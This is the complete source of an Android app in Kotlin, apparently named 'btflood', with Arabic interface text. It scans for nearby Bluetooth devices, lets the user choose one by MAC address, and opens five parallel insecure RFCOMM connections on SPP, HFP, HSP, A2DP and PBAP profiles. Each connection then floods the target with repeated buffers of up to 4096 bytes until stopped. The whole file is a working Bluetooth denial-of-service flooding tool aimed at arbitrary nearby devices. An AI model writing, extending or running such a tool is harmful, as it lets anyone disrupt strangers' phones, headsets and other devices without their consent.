package com.example.btflood

import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothSocket
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import java.io.OutputStream
import java.util.UUID
import kotlin.concurrent.thread

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var logText: TextView
    private lateinit var macInput: EditText
    private lateinit var startBtn: Button
    private lateinit var stopBtn: Button
    private lateinit var scanBtn: Button
    private lateinit var devicesList: LinearLayout

    private val adapter: BluetoothAdapter? = BluetoothAdapter.getDefaultAdapter()
    private var isFlooding = false

    private val UUIDs = listOf(
        UUID.fromString("00001101-0000-1000-8000-00805F9B34FB"), // SPP
        UUID.fromString("0000111E-0000-1000-8000-00805F9B34FB"), // HFP
        UUID.fromString("0000111F-0000-1000-8000-00805F9B34FB"), // HSP
        UUID.fromString("0000110B-0000-1000-8000-00805F9B34FB"), // A2DP
        UUID.fromString("0000112F-0000-1000-8000-00805F9B34FB")  // PBAP
    )

    private val receiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (BluetoothDevice.ACTION_FOUND == intent.action) {
                val device: BluetoothDevice? =
                    intent.getParcelableExtra(BluetoothDevice.EXTRA_DEVICE)
                device?.let {
                    val name = try { it.name ?: "بدون اسم" } catch (e: SecurityException) { "بدون اسم" }
                    val mac = it.address
                    addDeviceButton(name, mac)
                }
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        statusText = findViewById(R.id.statusText)
        logText = findViewById(R.id.logText)
        macInput = findViewById(R.id.macInput)
        startBtn = findViewById(R.id.startBtn)
        stopBtn = findViewById(R.id.stopBtn)
        scanBtn = findViewById(R.id.scanBtn)
        devicesList = findViewById(R.id.devicesList)

        requestPermissions()

        scanBtn.setOnClickListener { startScan() }

        startBtn.setOnClickListener {
            val mac = macInput.text.toString().trim()
            if (mac.isEmpty()) {
                statusText.text = "الحالة: أدخل عنوان MAC أو اختار جهاز"
                return@setOnClickListener
            }
            startFlood(mac)
        }

        stopBtn.setOnClickListener {
            isFlooding = false
            statusText.text = "الحالة: تم إيقاف الإغراق"
            logText.text = "السجل: تم الإيقاف"
        }
    }

    private fun requestPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            ActivityCompat.requestPermissions(this, arrayOf(
                Manifest.permission.BLUETOOTH_SCAN,
                Manifest.permission.BLUETOOTH_CONNECT
            ), 1)
        } else {
            ActivityCompat.requestPermissions(this,
                arrayOf(Manifest.permission.ACCESS_FINE_LOCATION), 1)
        }
    }

    private fun startScan() {
        if (adapter == null) {
            statusText.text = "الحالة: البلوتوث غير متاح"
            return
        }
        if (adapter.isDiscovering) adapter.cancelDiscovery()
        devicesList.removeAllViews()
        statusText.text = "الحالة: جاري البحث..."

        registerReceiver(receiver, IntentFilter(BluetoothDevice.ACTION_FOUND))
        adapter.startDiscovery()
    }

    private fun addDeviceButton(name: String, mac: String) {
        val btn = Button(this)
        btn.text = "$name\n$mac"
        btn.setOnClickListener {
            macInput.setText(mac)
            statusText.text = "الحالة: تم اختيار $name"
            adapter?.cancelDiscovery()
        }
        devicesList.addView(btn)
    }

    private fun startFlood(mac: String) {
        if (isFlooding) return
        val device: BluetoothDevice? = try {
            adapter?.getRemoteDevice(mac)
        } catch (e: IllegalArgumentException) {
            statusText.text = "الحالة: عنوان MAC غير صحيح"
            return
        }
        if (device == null) {
            statusText.text = "الحالة: البلوتوث غير متاح"
            return
        }

        isFlooding = true
        startBtn.isEnabled = false
        stopBtn.isEnabled = true
        statusText.text = "الحالة: جاري الإغراق..."
        logText.text = "السجل: بدء الإغراق على $mac"

        adapter?.cancelDiscovery()

        // 5 Threads متوازية، كل واحد يجرب UUID مختلف
        for (i in 0 until 5) {
            val uuid = UUIDs[i % UUIDs.size]
            thread {
                try {
                    val socket: BluetoothSocket =
                        device.createInsecureRfcommSocketToServiceRecord(uuid)
                    socket.connect()

                    val output: OutputStream = socket.outputStream
                    var count = 0

                    while (isFlooding) {
                        val size = when (count % 4) {
                            0 -> 512
                            1 -> 1024
                            2 -> 2048
                            else -> 4096
                        }
                        val payload = ByteArray(size) { 0x41 }
                        try {
                            output.write(payload)
                            output.flush()
                            count++
                            if (count % 50 == 0) {
                                runOnUiThread {
                                    logText.text = "السجل: Thread $i أرسل $count دفعة"
                                }
                            }
                        } catch (e: Exception) {
                            break
                        }
                    }
                    socket.close()
                } catch (e: Exception) {
                    runOnUiThread {
                        logText.text = "السجل: Thread $i فشل - ${e.message}"
                    }
                }
            }
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        isFlooding = false
        try { unregisterReceiver(receiver) } catch (e: Exception) {}
        adapter?.cancelDiscovery()
    }
}
